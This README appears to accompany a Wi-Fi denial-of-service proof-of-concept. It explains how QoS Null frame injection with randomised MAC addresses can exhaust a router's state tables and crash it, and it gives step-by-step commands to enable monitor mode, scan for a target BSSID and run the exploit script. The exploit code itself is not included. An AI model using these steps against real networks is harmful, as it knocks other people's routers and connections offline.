# Arshman-Rand QoS Lockup 🚀

A high-performance Python Proof of Concept (PoC) designed to test the resilience of SOHO wireless routers against resource exhaustion via QoS Null frame injection and Source MAC randomization.

## 🔬 Vulnerability Overview
The **Arshman-Rand** logic exploits the way certain wireless firmware implementations handle high-priority Quality of Service (QoS) frames. By rapidly cycling through unique MAC addresses using `RandMAC()`, the tool forces the target hardware to:
1. **Exhaust State Tables:** Fills the router's RAM with thousands of unique station entries.
2. **Scheduler Deadlock:** Overloads the packet scheduler with priority management tasks.
3. **Kernel Panic/DoS:** Triggers a complete hardware-level lockup or kernel crash.

## 🛠️ Prerequisites & Setup
Before running the script, ensure you have a wireless adapter that supports **Monitor Mode** and **Packet Injection**.

### 1. Install Dependencies
```bash
pip install scapy netaddr

# Step A: Start monitor mode
sudo airmon-ng start wlan0

# Step B: Scan for target BSSID and Channel
sudo airodump-ng wlan0mon

# Step C: Lock interface to the target channel (Example: Channel 6)
sudo iwconfig wlan0mon channel 6

# Step D: Run the Exploit
sudo python3 QoS.py
